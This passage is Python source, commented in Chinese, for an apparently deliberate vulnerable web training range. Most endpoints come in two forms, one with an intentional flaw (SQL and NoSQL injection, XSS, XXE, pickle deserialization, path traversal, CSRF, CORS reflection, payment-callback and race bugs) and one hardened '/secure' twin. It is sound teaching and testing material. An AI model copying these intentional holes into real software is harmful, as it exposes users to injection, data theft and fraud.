                        data[alias] = {"__typename": "Order", "id": int(ident), "item": o["item"],
                                       "secret": o["secret"], "owner": o["owner"]}
        # 无别名的简单查询
        if not data:
            m = re.search(r"\b(user|order)\s*\(\s*id\s*:\s*(\d+)\s*\)", q)
            if m:
                ident = int(m.group(2))
                if m.group(1) == "user":
                    data[m.group(1)] = {"__typename": "User", "id": ident,
                                        "username": "user%s" % ident, "email": "user%s@corp.test" % ident,
                                        "role": "user", "passwordHash": "md5-%s" % ident}
                else:
                    if secure:
                        claims, err = check_jwt(self.cookie_token() or "")
                        if err or not claims:
                            errs.append({"message": "unauthorized"})
                            return {"errors": errs}, errs
                        o = ORDERS.get(ident)
                        if not o or o["owner"] != claims["user"]:
                            errs.append({"message": "forbidden"})
                            return {"errors": errs}, errs
                    else:
                        o = ORDERS.get(ident)
                    if o:
                        data[m.group(1)] = {"__typename": "Order", "id": ident, "item": o["item"],
                                            "secret": o["secret"], "owner": o["owner"]}
        if not data and not errs:
            errs.append({"message": "Cannot query field on type \"Query\"."})
        return ({"data": data, "errors": errs} if errs and not data else {"data": data}), errs

    def graphql_get(self, path, q):
        secure = path.endswith("/secure")
        query = (q.get("query") or [""])[0]
        variables = {}
        if q.get("variables"):
            try:
                variables = json.loads(q["variables"][0])
            except Exception:
                variables = {}
        data, errs = self.graphql_exec(query, variables, secure)
        self.json(200, data)

    # ---------- 缓存投毒（缓存键忽略请求头） ----------
    def cache_get(self, path):
        secure = path.endswith("/secure")
        # 非键输入：X-Forwarded-Host 不进缓存键，漏洞版会把它回显进页面
        xfh = self.headers.get("X-Forwarded-Host", "")
        if secure:
            # 加固：响应不可被缓存，且不回显该头
            body = "<html><body>host=%s</body></html>" % (self.headers.get("Host", "") or "")
            self.reply(200, body, "text/html; charset=utf-8", {"Cache-Control": "no-store"})
            return
        key = "/cache/page"
        # 漏洞语义：缓存键只有路径（忽略请求头），而源站在处理请求时会回显非键输入。
        # 因此「带非键输入的请求」会用带标记的内容重新生成并覆盖缓存条目 —— 这正是投毒的效果：
        # 之后任何不带该头的访客拿到的都是被污染的版本。
        body = "<html><body>host=%s</body></html>" % (xfh or "default.local")
        if xfh:
            CACHE_STORE[key] = body
            self.reply(200, body, "text/html; charset=utf-8",
                       {"Cache-Control": "public, max-age=300", "X-Cache": "MISS", "Age": "0"})
            return
        if key in CACHE_STORE:
            # 命中缓存：返回之前被投毒的正文（连同 Age 头，证明是缓存里的内容）
            self.reply(200, CACHE_STORE[key], "text/html; charset=utf-8",
                       {"Cache-Control": "public, max-age=300", "X-Cache": "HIT", "Age": "42"})
            return
        CACHE_STORE[key] = body
        self.reply(200, body, "text/html; charset=utf-8",
                   {"Cache-Control": "public, max-age=300", "X-Cache": "MISS", "Age": "0"})

    # ---------- 组件管理端未授权（actuator 风格） ----------
    def actuator_get(self, path):
        secure = path.endswith("/secure")
        if secure:
            self.json(403, {"error": "Forbidden", "message": "actuator endpoints are restricted"})
            return
        # 漏洞：未授权读到环境变量（含数据库密码）
        props = {
            "java.version": "17.0.9",
            "DB_URL": "jdbc:mysql://10.0.0.5:3306/shop",
            "DB_PASSWORD": "RANGE-DB-PASSWORD-SECRET",
            "REDIS_PASSWORD": "RANGE-REDIS-SECRET",
        }
        self.json(200, {"activeProfiles": ["prod"],
                        "propertySources": [{"name": "systemProperties", "properties": props}]})

    # ---------- DOM 型 XSS / 点击劫持（GET，返回 HTML 页面） ----------
    def client_side_get(self, path):
        if path.startswith("/dom/search"):
            secure = path.endswith("/secure")
            # 两版的页面逻辑相同：读取地址栏里的 q 参数，把「搜索词」显示在结果区。
            # 漏洞版用 innerHTML 直接写入（q 里的 HTML 会被浏览器解析执行）；
            # 加固版用 textContent（q 永远只作为文字显示）。
            js = ("document.getElementById('kw').textContent = kw;"
                  if secure else
                  "document.getElementById('kw').innerHTML = '结果：' + kw;")
            page = ("<!doctype html><meta charset=utf-8><title>搜索</title>"
                    "<h1>商品搜索</h1><div id=kw></div><ul id=list></ul>"
                    "<script>"
                    "var kw = new URLSearchParams(location.search).get('q') || '';"
                    + js +
                    "</script>")
            self.reply(200, page, "text/html; charset=utf-8")
        elif path.startswith("/account/settings"):
            secure = path.endswith("/secure")
            extra = {}
            if secure:
                # 加固：两道防嵌入响应头。CSP frame-ancestors 是现代浏览器的标准做法，X-Frame-Options 兼容旧浏览器。
                extra = {"X-Frame-Options": "DENY",
                         "Content-Security-Policy": "frame-ancestors 'none'"}
            page = ("<!doctype html><meta charset=utf-8><title>账户设置</title>"
                    "<h1>账户设置</h1>"
                    "<button onclick=\"this.textContent='已绑定';this.disabled=true\">绑定手机号（一键完成）</button>")
            self.reply(200, page, "text/html; charset=utf-8", extra)
        else:
            self.json(404, {"error": "no such endpoint"})

    # ---------- 会话 / 验证码 / 信息泄露 / 越权 / CORS（GET） ----------
    def misc_get(self, path, q):
        token = self.cookie_token() or self.headers.get("Authorization", "").replace("Bearer ", "") or ""
        if path == "/captcha/new":
            cid, ans = "cap-%d" % (len(CAPTCHAS) + 1), "%04d" % ((len(CAPTCHAS) * 37) % 10000)
            CAPTCHAS[cid] = ans
            self.json(200, {"captcha_id": cid, "image": "(svg " + cid + ")"})
        elif path == "/captcha/leaky":
            # 漏洞：响应里直接把答案返回（常见于前端比对答案的实现）
            cid, ans = "leak-%d" % (len(CAPTCHAS) + 1), "%04d" % ((len(CAPTCHAS) * 53) % 10000)
            CAPTCHAS[cid] = ans
            self.json(200, {"captcha_id": cid, "image": "(svg)", "answer": ans})
        elif path == "/auth/secure/me":
            claims, err = check_jwt_secure(token)
            if err or not claims:
                self.json(401, {"error": err or "auth required"}); return
            self.json(200, {"user": claims["user"]})
        elif path == "/api/me":
            # 漏洞：接口返回了超出需要的字段（密码哈希、内部备注）
            claims, err = check_jwt(token)
            if err or not claims:
                self.json(401, {"error": "auth required"}); return
            self.json(200, {"user": claims["user"], "email": EMAILS.get(claims["user"], ""),
                            "password_hash": hashlib.md5(USER_PASSWORDS.get(claims["user"], "").encode()).hexdigest(),
                            "internal_note": "vip-tier-3, manual-review-flag"})
        elif path == "/api/me/clean":
            claims, err = check_jwt_secure(token)
            if err or not claims:
                self.json(401, {"error": err or "auth required"}); return
            self.json(200, {"user": claims["user"], "email": EMAILS.get(claims["user"], "")})
        elif path == "/debug/error":
            # 漏洞：报错页把堆栈、文件路径、框架版本直接返回
            self.reply(500, "Traceback (most recent call last):\n  File \"/srv/shop/app/controllers/order.py\", line 88, in create\n"
                            "    total = qty * price\nTypeError: unsupported operand type(s)\n"
                            "Framework: ShopFramework 2.3.1 / Python 3.8.10", "text/plain; charset=utf-8")
        elif path == "/backup.zip.bak":
            # 漏洞：备份文件留在 Web 目录可直接下载（内容为模拟数据）
            self.reply(200, "-- mock dump --\nINSERT INTO users VALUES ('alice','5f4dcc3b5aa765d61d8327deb882cf99');\n"
                            "INSERT INTO config VALUES ('pay_key','range-gateway-key');\n",
                       "application/octet-stream")
        elif path == "/api/users":
            # 漏洞：管理接口只校验「已登录」，不校验角色 → 普通用户 bob 也能调（垂直越权）
            claims, err = check_jwt(token)
            if err or not claims:
                self.json(401, {"error": "auth required"}); return
            self.json(200, {"users": [{"user": u, "role": ROLES.get(u, "user")} for u in sorted(ROLES)]})
        elif path == "/api/users/secure":
            claims, err = check_jwt_secure(token)
            if err or not claims:
                self.json(401, {"error": err or "auth required"}); return
            if claims["user"] not in ROLES or ROLES[claims["user"]] != "admin":
                self.json(403, {"error": "admin only"}); return
            self.json(200, {"users": [{"user": u, "role": r} for u, r in sorted(ROLES.items())]})
        elif path == "/api/cors":
            # 漏洞：反射任意 Origin 且允许携带凭据 → 第三方页面可读取登录用户的数据
            origin = self.headers.get("Origin", "")
            extra = {}
            if origin:
                extra = {"Access-Control-Allow-Origin": origin, "Access-Control-Allow-Credentials": "true",
                         "Vary": "Origin"}
            self.reply(200, json.dumps({"user": "alice", "email": EMAILS.get("alice", ""), "orders": [1001]}),
                       extra=extra)
        elif path == "/api/cors/secure":
            # 加固版：固定白名单，不在白名单的 Origin 不下发 CORS 头
            origin = self.headers.get("Origin", "")
            extra = {}
            if origin in ("http://127.0.0.1:%d" % self.server.server_address[1], "https://shop.example"):
                extra = {"Access-Control-Allow-Origin": origin, "Vary": "Origin"}
            self.reply(200, json.dumps({"user": "alice"}), extra=extra)
        elif path.startswith("/product/reviews"):
            secure = path.endswith("/secure")
            items = []
            for r in REVIEWS[-20:]:
                if secure:
                    items.append("<li>" + html.escape(r["author"]) + "：" + html.escape(r["text"]) + "</li>")  # 加固：输出前转义
                else:
                    items.append("<li>" + r["author"] + "：" + r["text"] + "</li>")                        # 漏洞：原样拼接进 HTML
            page = ("<!doctype html><meta charset=utf-8><title>商品评价</title><h1>商品评价</h1><ul>"
                    + "".join(items) + "</ul>")
            self.reply(200, page, "text/html; charset=utf-8")
        elif path.startswith("/download"):
            name = (q.get("file") or [""])[0]
            secure = path.endswith("/secure")
            if secure:
                # 加固：先规范化，再确认解析后的绝对路径仍在根目录内
                fp = os.path.realpath(os.path.join(FILES_ROOT, name))
                if not fp.startswith(os.path.realpath(FILES_ROOT) + os.sep):
                    self.json(403, {"error": "path outside root"}); return
            else:
                # 漏洞：直接拼接，../ 不做任何处理。
                # 靶场沙箱：只放行本进程自建的「根目录」与「同级诱饵目录」，其他真实文件一律 404——
                # 漏洞语义（../ 越出根目录读到诱饵配置）保留，但不会读到系统上的任何真实文件。
                fp = os.path.join(FILES_ROOT, name)
                real = os.path.realpath(fp)
                allowed = (os.path.realpath(FILES_ROOT) + os.sep, os.path.realpath(FILES_BAIT_DIR) + os.sep)
                if not any(real.startswith(a) for a in allowed):
                    self.json(404, {"error": "not found"}); return
            if not os.path.isfile(fp):
                self.json(404, {"error": "not found"}); return
            with open(fp, encoding="utf-8", errors="ignore") as f:
                self.reply(200, f.read(), "text/plain; charset=utf-8")
        else:
            self.json(404, {"error": "no such endpoint"})

    # ---------- 注入类新增：CRLF 头注入 / CSV 公式导出 / XXE 导入 ----------
    def go_get(self, path, q):
        nxt = (q.get("next") or ["/"])[0]
        if path == "/go/secure":
            # 加固：只允许站内相对路径；含 CR/LF 或协议相对地址一律 400
            if any(c in nxt for c in "\r\n") or not nxt.startswith("/") or nxt.startswith("//"):
                self.json(400, {"error": "invalid redirect target"})
                return
            self.reply(302, "redirecting", "text/plain; charset=utf-8",
                       {"Location": nxt, "Set-Cookie": "visited=1; Path=/"})
            return
        # 漏洞：next 解码后原样进 Location 头，CR/LF 会拆出额外响应头（响应拆分 / 头注入）
        loc = nxt if nxt.startswith("/") else "/" + nxt
        self.reply(302, "redirecting", "text/plain; charset=utf-8",
                   {"Location": loc, "Set-Cookie": "visited=1; Path=/"})

    def export_get(self, path):
        secure = path.endswith("/secure.csv")
        data = csv_export_reviews(secure)
        self.reply(200, data, "text/csv; charset=utf-8",
                   {"Content-Disposition": "attachment; filename=reviews.csv"})

    def import_post(self, path):
        raw = self.body_str()
        if path.endswith("/secure"):
            # 加固：直接拒绝任何 DTD/实体声明（等价于 defusedxml / 关闭 DTD 的解析器）
            if re.search(r"<!DOCTYPE|<!ENTITY", raw, re.I):
                self.json(400, {"error": "DTD/ENTITY is not allowed"})
                return
            self.json(200, {"imported": True, "items": len(re.findall(r"<item", raw, re.I))})
            return
        # 漏洞：按用户提交的 DTD 展开外部实体（沙箱限定的 file:// 读取）
        out, ents = xxe_expand(raw)
        self.json(200, {"imported": True, "entities": len(ents), "xml": out[:2000]})

    # ---------- 注入深度：盲注逐位读 / UNION / 堆叠 / ORDER BY / 带外时间差 / WAF 过滤 ----------
    def deep_get(self, path, q):
        if path.startswith("/api/products"):
            self.deep_products(path, q)
        elif path.startswith("/api/orders"):
            self.deep_orders(path, q)
        elif path.startswith("/api/lookup"):
            self.deep_lookup(path, q)
        elif path.startswith("/api/filter"):
            self.deep_filter(path, q)
        else:
            self.json(404, {"error": "no such endpoint"})

    def deep_products(self, path, q):
        """商品搜索。漏洞版把 q 拼进 WHERE；三个变体：
        /api/products        报错回显 + 布尔可判 + UNION 可用 + 支持堆叠
        /api/products/noerr  关闭报错回显（只返回 200 + 行数）——证明无报错时仍能判别
        /api/products/secure 参数化查询"""
        term = (q.get("q") or [""])[0]
        con = deep_db()
        try:
            if path.endswith("/secure"):
                cur = con.execute("SELECT id, name, price FROM products WHERE name = ?", (term,))
                self.json(200, {"rows": cur.fetchall()})
                return
            noerr = path.endswith("/noerr")
            sql = "SELECT id, name, price FROM products WHERE name LIKE '%" + term + "%'"
            try:
                if ";" in sql:
                    # 堆叠注入：分号后第二条语句必须真正执行。python sqlite3 的 execute() 拒绝多语句，
                    # 这里用 executescript——它正是「把整段用户输入当脚本跑」的语义。
                    con.executescript(sql)
                    rows = con.execute("SELECT id, name, price FROM products WHERE name LIKE ?",
                                       ("%" + term.split(";")[0] + "%",)).fetchall()
                else:
                    rows = con.execute(sql).fetchall()
                con.commit()
                self.json(200, {"rows": rows})
            except Exception as e:
                con.rollback()
                if noerr:
                    self.json(200, {"rows": []})   # 关闭报错：统一返回空结果
                else:
                    self.reply(500, "query failed: " + str(e), "text/plain; charset=utf-8")
        finally:
            con.close()

    def deep_orders(self, path, q):
        """订单列表。漏洞版把 sort 拼进 ORDER BY（列名位，无法用引号闭合）；
        case-when 两个分支返回的排序必须不同才能判别——这里用 id 与 secret 两列，
        id 升序是 alice→bob，secret 升序是 bob→alice，顺序翻转即布尔可判。
        /api/orders/secure 用白名单校验列名。"""
        sort = (q.get("sort") or ["id"])[0]
        con = deep_db()
        try:
            if path.endswith("/secure"):
                allowed = {"id": "id", "owner": "owner", "secret": "secret"}
                col = allowed.get(sort)
                if col is None:
                    self.json(400, {"error": "invalid sort column"}); return
                cur = con.execute("SELECT id, owner FROM orders ORDER BY " + col)
                self.json(200, {"rows": cur.fetchall()})
                return
            try:
                cur = con.execute("SELECT id, owner FROM orders ORDER BY " + sort)
                self.json(200, {"rows": cur.fetchall()})
            except Exception as e:
                self.reply(500, "sort failed: " + str(e), "text/plain; charset=utf-8")
        finally:
            con.close()

    def deep_lookup(self, path, q):
        """按 IP 查归属。漏洞版把 ip 拼进查询文本：payload 里的 heavy 笛卡尔积子查询会被 SQLite
        真实执行，耗时来自 SQL 本身（3000 行自连接约 0.24s），不是探针里写死的 sleep。
        判定只依赖响应耗时、不看响应内容。
        /api/lookup/secure 参数化：payload 只作为参数值，永远进不了查询文本，耗时与基线一致。"""
        ip = (q.get("ip") or [""])[0]
        con = deep_db()
        try:
            if path.endswith("/secure"):
                cur = con.execute("SELECT ? AS ip, 'local' AS region", (ip,))
                self.json(200, {"row": cur.fetchone()})
                return
            try:
                cur = con.execute("SELECT '" + ip + "' AS ip, 'local' AS region")
                self.json(200, {"row": cur.fetchone()})
            except Exception as e:
                self.reply(500, "lookup failed: " + str(e), "text/plain; charset=utf-8")
        finally:
            con.close()

    def deep_filter(self, path, q):
        """带关键字黑名单的过滤接口。漏洞版：先过 waf_filter（删关键字）再拼接——
        只删词不做参数化，可被等价变形（双写、内联注释、大小写）绕过；
        /api/filter/secure 参数化，绕过不成立。"""
        tag = (q.get("tag") or [""])[0]
        con = deep_db()
        try:
            if path.endswith("/secure"):
                cur = con.execute("SELECT id, name FROM products WHERE name = ?", (tag,))
                self.json(200, {"rows": cur.fetchall()})
                return
            filtered = waf_filter(tag)
            try:
                cur = con.execute("SELECT id, name FROM products WHERE name LIKE '%" + filtered + "%'")
                self.json(200, {"rows": cur.fetchall(), "filtered": filtered != tag})
            except Exception as e:
                self.reply(500, "filter failed: " + str(e), "text/plain; charset=utf-8")
        finally:
            con.close()

    def coupon_post(self, path):
        """JSON 内嵌注入。漏洞版：body 里的 code 值被拼进 SQL（两层解析：先 JSON 再 SQL）；
        /api/coupon/secure 参数化。"""
        try:
            obj = json.loads(self.body_str() or "{}")
        except Exception:
            self.json(400, {"error": "bad json"}); return
        code = obj.get("code", "")
        if not isinstance(code, str):
            self.json(400, {"error": "code must be a string"}); return
        con = deep_db()
        try:
            if path.endswith("/secure"):
                cur = con.execute("SELECT id, name FROM products WHERE name = ?", (code,))
                self.json(200, {"coupon": code[:40], "rows": cur.fetchall()})
                return
            try:
                cur = con.execute("SELECT id, name FROM products WHERE name = '" + code + "'")
                self.json(200, {"coupon": code[:40], "rows": cur.fetchall()})
            except Exception as e:
                self.reply(500, "coupon failed: " + str(e), "text/plain; charset=utf-8")
        finally:
            con.close()

    def do_POST(self):
        pr = urllib.parse.urlparse(self.path)
        if pr.path == "/login":
            try:
                form = urllib.parse.parse_qs(self.body_str())
                user, pwd = form.get("user", [""])[0], form.get("pass", [""])[0]
            except Exception:
                self.json(400, {"error": "bad body"}); return
            if USERS.get(user) == pwd:
                self.json(200, {"token": issue_jwt(user), "user": user})
            elif user not in USERS:
                # 漏洞：对不存在的账号返回不同文案 → 可枚举有效账号（为撞库提供目标清单）
                self.json(401, {"error": "user not found"})
            else:
                self.json(401, {"error": "bad credentials"})
        elif pr.path == "/login-secure":
            # 加固版登录：会话 Cookie 带 HttpOnly + SameSite=Lax，token 绑定会话版本
            form = urllib.parse.parse_qs(self.body_str())
            user, pwd = form.get("user", [""])[0], form.get("pass", [""])[0]
            if USER_PASSWORDS.get(user) != pwd:
                self.json(401, {"error": "bad credentials"}); return
            tok = issue_jwt(user, versioned=True)
            self.reply(200, json.dumps({"token": tok, "user": user}),
                       extra={"Set-Cookie": "token=" + tok + "; Path=/; HttpOnly; SameSite=Lax; Secure"})
        elif pr.path == "/auth/logout":
            # 漏洞：登出只回成功，不吊销 token（旧 token 继续有效到过期）
            self.json(200, {"logged_out": True})
        elif pr.path == "/auth/logout/secure":
            token = self.cookie_token() or self.headers.get("Authorization", "").replace("Bearer ", "") or ""
            REVOKED_SECURE.add(token)
            SESSION_VERSION[claims_user(token)] = SESSION_VERSION.get(claims_user(token), 1) + 1
            self.json(200, {"logged_out": True, "revoked": True})
        elif pr.path == "/auth/password":
            form = urllib.parse.parse_qs(self.body_str())
            user, old, new = (form.get("user", [""])[0], form.get("old", [""])[0], form.get("new", [""])[0])
            if USER_PASSWORDS.get(user) != old:
                self.json(401, {"error": "wrong password"}); return
            USER_PASSWORDS[user] = new
            self.json(200, {"changed": True, "sessions_revoked": False})   # 漏洞：不吊销其他会话
        elif pr.path == "/auth/password/secure":
            form = urllib.parse.parse_qs(self.body_str())
            user, old, new = (form.get("user", [""])[0], form.get("old", [""])[0], form.get("new", [""])[0])
            if USER_PASSWORDS.get(user) != old:
                self.json(401, {"error": "wrong password"}); return
            USER_PASSWORDS[user] = new
            SESSION_VERSION[user] = SESSION_VERSION.get(user, 1) + 1   # 加固：改密后所有旧会话失效
            self.json(200, {"changed": True, "sessions_revoked": True})
        elif pr.path.startswith("/captcha/"):
            form = urllib.parse.parse_qs(self.body_str())
            cid, ans = form.get("captcha_id", [""])[0], form.get("answer", [""])[0]
            if pr.path == "/captcha/verify":
                # 漏洞：只比对答案，不绑定会话、用后不失效 → 同一验证码可无限重用
                self.json(200, {"ok": CAPTCHAS.get(cid) == ans, "reusable": True})
            elif pr.path == "/captcha/secure":
                if cid in CAPTCHA_USED:
                    self.json(400, {"ok": False, "error": "captcha already used"}); return
                if CAPTCHAS.get(cid) != ans:
                    self.json(400, {"ok": False, "error": "wrong captcha"}); return
                CAPTCHA_USED.add(cid)   # 加固：一次性
                self.json(200, {"ok": True})
            elif pr.path == "/captcha/client-only":
                # 漏洞：服务端完全不校验，直接放行（校验只在前端 JS 里做）
                self.json(200, {"ok": True})
            else:
                self.json(404, {"error": "no such captcha endpoint"})
        elif pr.path == "/reviews":
            # 存储型 XSS 的写入点：评价内容不做任何过滤
            form = urllib.parse.parse_qs(self.body_str())
            REVIEWS.append({"author": form.get("author", ["guest"])[0], "text": form.get("text", [""])[0]})
            self.json(200, {"stored": True, "total": len(REVIEWS)})
        elif pr.path in ("/graphql", "/graphql/secure"):
            # GraphQL 的 POST 形态：JSON body 带 query/variables
            try:
                obj = json.loads(self.body_str() or "{}")
            except Exception:
                self.json(400, {"error": "bad json"}); return
            data, _ = self.graphql_exec(obj.get("query", ""), obj.get("variables") or {},
                                        pr.path.endswith("/secure"))
            self.json(200, data)
        elif pr.path in ("/deserialize", "/deserialize/secure"):
            # Python pickle 反序列化入口。漏洞版：真的反序列化并执行 gadget（只允许无害的 sleep/echo）；
            # 加固版：拒绝一切非白名单格式（返回 400，不进入 pickle.loads）。
            raw = self.body_str()
            if pr.path.endswith("/secure"):
                self.json(400, {"error": "unsupported payload format"})
                return
            try:
                blob = base64.b64decode(raw, validate=True)
            except Exception:
                self.json(400, {"error": "bad base64"}); return
            # 漏洞点：直接对用户数据调用 pickle.loads
            try:
                obj = pickle.loads(blob)
                self.json(200, {"ok": True, "result": str(obj)[:100]})
            except Exception as e:
                self.json(200, {"ok": False, "error": str(e)[:120]})
        elif pr.path.startswith("/api/login-limit"):
            # 登录限流。漏洞版：无论失败多少次都不限速；加固版：按「账号 + 来源 IP」滑动窗口
            form = urllib.parse.parse_qs(self.body_str())
            user = form.get("user", [""])[0]
            if pr.path.endswith("/secure"):
                key = (user, self.client_address[0])
                now = time.time()
                with RATE_LOCK:
                    hits = [t for t in RATE_LIMIT.get(key, []) if now - t < RATE_LIMIT_WINDOW]
                    if len(hits) >= RATE_LIMIT_MAX:
                        RATE_LIMIT[key] = hits
                        self.json(429, {"error": "too many attempts", "retry_after": int(RATE_LIMIT_WINDOW - (now - hits[0]))})
                        return
                    hits.append(now)
                    RATE_LIMIT[key] = hits
            self.json(401, {"error": "bad credentials"})
        elif pr.path == "/redeem":
            form = urllib.parse.parse_qs(self.body_str())
            code = form.get("code", [""])[0]
            st = CODES.get(code)
            if st is None:
                self.json(200, {"result": "unknown code"}); return
            if st["used"]:  # 漏洞：check 后延迟再 write（write 不复查）—— 经典 TOCTOU
                self.json(200, {"result": "already used"}); return
            time.sleep(0.05)
            with REDEEM_LOCK:
                st["used"] = True
            self.json(200, {"result": "redeemed: ok"})
        elif pr.path == "/upload":
            ctype = self.headers.get("Content-Type", "")
            if "multipart/form-data" not in ctype:
                self.json(400, {"error": "multipart required"}); return
            body = self.rfile.read(int(self.headers.get("Content-Length", 0) or 0))
            m = re.search(rb'name="([^"]*)"; filename="([^"]*)"\r\nContent-Type: ([^\r\n]*)\r\n\r\n', body)
            if not m:
                self.json(400, {"error": "no file part"}); return
            field, fname, fct = m.group(1).decode(), m.group(2).decode(), m.group(3).decode()
            start = m.end()
            end = body.find(b"\r\n--", start)
            content = body[start:end if end != -1 else len(body)]
            safe = os.path.basename(fname)
            if not safe or safe.startswith(".") and safe != ".htaccess":
                self.json(400, {"error": "bad name"}); return
            with open(os.path.join(UPDIR, safe), "wb") as f: f.write(content)
            # 漏洞：不做任何后缀/内容过滤；回显可访问路径
            self.json(200, {"saved": safe, "url": "/up/" + urllib.parse.quote(safe), "size": len(content)})
        elif pr.path == "/oauth/token":
            form = urllib.parse.parse_qs(self.body_str())
            code, rid = form.get("code", [""])[0], form.get("redirect_uri", [""])[0]
            info = OAUTH_CODES.get(code)
            if not info:
                self.json(400, {"error": "bad code"}); return
            # 缺陷 2：used 标记只写不查 → 授权码可无限次兑换
            OAUTH_CODES[code]["used"] = True
            self.json(200, {"access_token": "AT-" + code, "user": info["user"], "note": "code accepted"})
        elif pr.path == "/merge":
            # 原型污染：合并用户 JSON 进"原型"，__proto__ 无守卫
            try:
                obj = json.loads(self.body_str() or "{}")
            except Exception:
                self.json(400, {"error": "bad json"}); return
            proto = obj.pop("__proto__", None)
            if isinstance(proto, dict):
                POLLUTED.update(proto)  # 漏洞：无 __proto__/constructor 守卫
            self.json(200, {"merged": obj})
        elif pr.path == "/nosql/login":
            # NoSQL 操作符注入：值是 dict 时按操作符解释（$ne/$regex/$gt）
            try:
                obj = json.loads(self.body_str() or "{}")
            except Exception:
                self.json(400, {"error": "bad json"}); return
            user, passw = obj.get("user"), obj.get("pass")
            rec = NOSQL_USERS.get(user if isinstance(user, str) else "")
            ok = False
            if rec:
                if isinstance(passw, dict):
                    op = next(iter(passw.items()), (None, None))
                    val = passw.get(op[0])
                    if op[0] == "$ne":
                        ok = val != rec["pw"]          # 漏洞：$ne 只要不是真密码就过
                    elif op[0] == "$regex":
                        ok = re.search(str(val), rec["pw"]) is not None
                    elif op[0] == "$gt":
                        ok = rec["pw"] > str(val)
                else:
                    ok = passw == rec["pw"]
            if ok:
                self.json(200, {"token": issue_jwt(user if isinstance(user, str) else ""), "user": user, "role": rec["role"]})
            else:
                self.json(401, {"error": "login failed"})
        elif pr.path == "/reset":
            form = urllib.parse.parse_qs(self.body_str())
            user = form.get("user", [""])[0]
            if user not in USERS:
                self.json(404, {"error": "no such user"}); return
            # 漏洞：重置链接的 host 取自 X-Forwarded-Host（可投毒）
            host = self.headers.get("X-Forwarded-Host") or self.headers.get("Host") or "range.local"
            token = hashlib.md5((user + str(time.time())).encode()).hexdigest()[:16]
            link = "https://" + host + "/reset-confirm?token=" + token + "&user=" + user
            RESET_TOKENS[user] = {"token": token, "link": link}
            self.json(200, {"sent": True, "user": user})
        elif pr.path == "/profile":
            form = urllib.parse.parse_qs(self.body_str())
            user, nick = form.get("user", [""])[0], form.get("nick", [""])[0]
            STORED_PROFILES[user] = nick   # 二阶注入的存储位（此处无过滤）
            self.json(200, {"stored": True, "user": user})
        elif pr.path == "/api/profile":
            # CSRF 漏洞版：Cookie 会话写端点，不要求 token、不校验 Origin、Cookie 无 SameSite
            claims, err = check_jwt(self.cookie_token() or "")
            if err or not claims:
                self.json(401, {"error": "auth required"}); return
            form = urllib.parse.parse_qs(self.body_str())
            email = form.get("email", [""])[0]
            EMAILS[claims["user"]] = email
            # 响应里重新下发会话 Cookie，且不带 SameSite —— 探针据此判定跨站可达性
            self.json_setcookie(200, {"updated": True, "user": claims["user"], "email": email},
                                "token=" + issue_jwt(claims["user"]) + "; Path=/; HttpOnly")
        elif pr.path == "/api/profile/secure":
            # CSRF 加固版：必须带 X-CSRF-Token（与会话绑定）且 Origin 在白名单
            claims, err = check_jwt(self.cookie_token() or "")
            if err or not claims:
                self.json(401, {"error": "auth required"}); return
            origin = self.headers.get("Origin", "")
            if origin and origin != "http://127.0.0.1:" + str(self.server.server_address[1]):
                self.json(403, {"error": "origin not allowed"}); return
            tok = self.headers.get("X-CSRF-Token", "")
            if not tok or not hmac.compare_digest(tok, csrf_token_for(claims["user"])):
                self.json(403, {"error": "csrf token missing or invalid"}); return
            form = urllib.parse.parse_qs(self.body_str())
            email = form.get("email", [""])[0]
            EMAILS[claims["user"]] = email
            self.json(200, {"updated": True, "user": claims["user"], "email": email})
        elif pr.path in ("/shop/order", "/shop/order/secure"):
            # 下单接口。漏洞版 /shop/order 信任客户端传来的 price / qty（隐藏字段、Copy as fetch 改包都打这里）；
            # 加固版 /shop/order/secure 只认服务端价目表，qty <= 0 拒绝 → 探针必须判安全。
            form = urllib.parse.parse_qs(self.body_str())
            sku = form.get("sku", [""])[0]
            qty_s = form.get("qty", ["1"])[0] or "1"
            price = {"card-week": 10, "card-year": 500}.get(sku)
            try:
                qty = int(float(qty_s))
            except ValueError:
                self.json(400, {"error": "bad qty"}); return
            if price is None:
                self.json(400, {"error": "bad sku"}); return
            vulnerable = pr.path == "/shop/order"
            if vulnerable and "price" in form:
                # 漏洞⓪：后端不重新核算价格，直接用前端传来的金额
                try:
                    price = float(form.get("price", [""])[0])
                except ValueError:
                    self.json(400, {"error": "bad price"}); return
            if not vulnerable and qty < 1:
                self.json(400, {"error": "bad qty"}); return   # 加固版：负数 / 0 数量拒绝（漏洞版放行）
            with SHOP_LOCK:
                SHOP_SEQ[0] += 1
                oid = str(SHOP_SEQ[0])
                card = next(iter(CARD_KEYS)) if CARD_KEYS else ""
                amount = round(price * qty, 2)
                SHOP_ORDERS[oid] = {"sku": sku, "qty": qty, "amount": amount,
                                    "currency": "CNY", "status": "pending", "card_key": card}
            self.json(200, {"order_id": oid, "amount": amount, "currency": "CNY", "status": "pending",
                            "pay_url": "/gateway/pay?order_id=" + oid})
        elif pr.path == "/shop/notify":
            # 支付回调：漏洞③④⑤ —— 不验签、不核对金额/币种、已支付订单重复回调会再次发货
            form = urllib.parse.parse_qs(self.body_str())
            oid = form.get("order_id", [""])[0]
            status = form.get("status", [""])[0]
            amount = form.get("amount", [""])[0]
            currency = form.get("currency", ["CNY"])[0]
            sig = form.get("sign", [""])[0]
            o = SHOP_ORDERS.get(oid)
            if not o:
                self.json(404, {"error": "no such order"}); return
            # 漏洞③：签名可选，缺失也放行（正确实现应强制校验）
            if sig and sig != pay_sign(oid, amount, status):
                self.json(400, {"error": "bad sign"}); return
            # 漏洞④：不核对实付金额与币种
            with SHOP_LOCK:
                if status == "SUCCESS":
                    # 漏洞⑤：无状态机与幂等，已 paid 的订单再次回调会再次「发货」
                    o["status"] = "paid"
                    o["shipped"] = o.get("shipped", 0) + 1
            self.json(200, {"received": True, "order_id": oid, "shipped": o.get("shipped", 0)})
        elif pr.path == "/shop/notify/secure":
            # 支付回调加固版：强制验签 + 核对金额/币种/商户号 + 状态机幂等 → 探针必须判安全
            form = urllib.parse.parse_qs(self.body_str())
            oid = form.get("order_id", [""])[0]
            status = form.get("status", [""])[0]
            amount = form.get("amount", [""])[0]
            currency = form.get("currency", [""])[0]
            merchant = form.get("merchant", [""])[0]
            sig = form.get("sign", [""])[0]
            o = SHOP_ORDERS.get(oid)
            if not o:
                self.json(404, {"error": "no such order"}); return
            if not sig or not hmac.compare_digest(sig, pay_sign(oid, amount, status)):
                self.json(400, {"error": "bad sign"}); return
            if merchant != "range-merchant":
                self.json(400, {"error": "merchant mismatch"}); return
            try:
                if int(float(amount)) != o["amount"] or currency != o["currency"]:
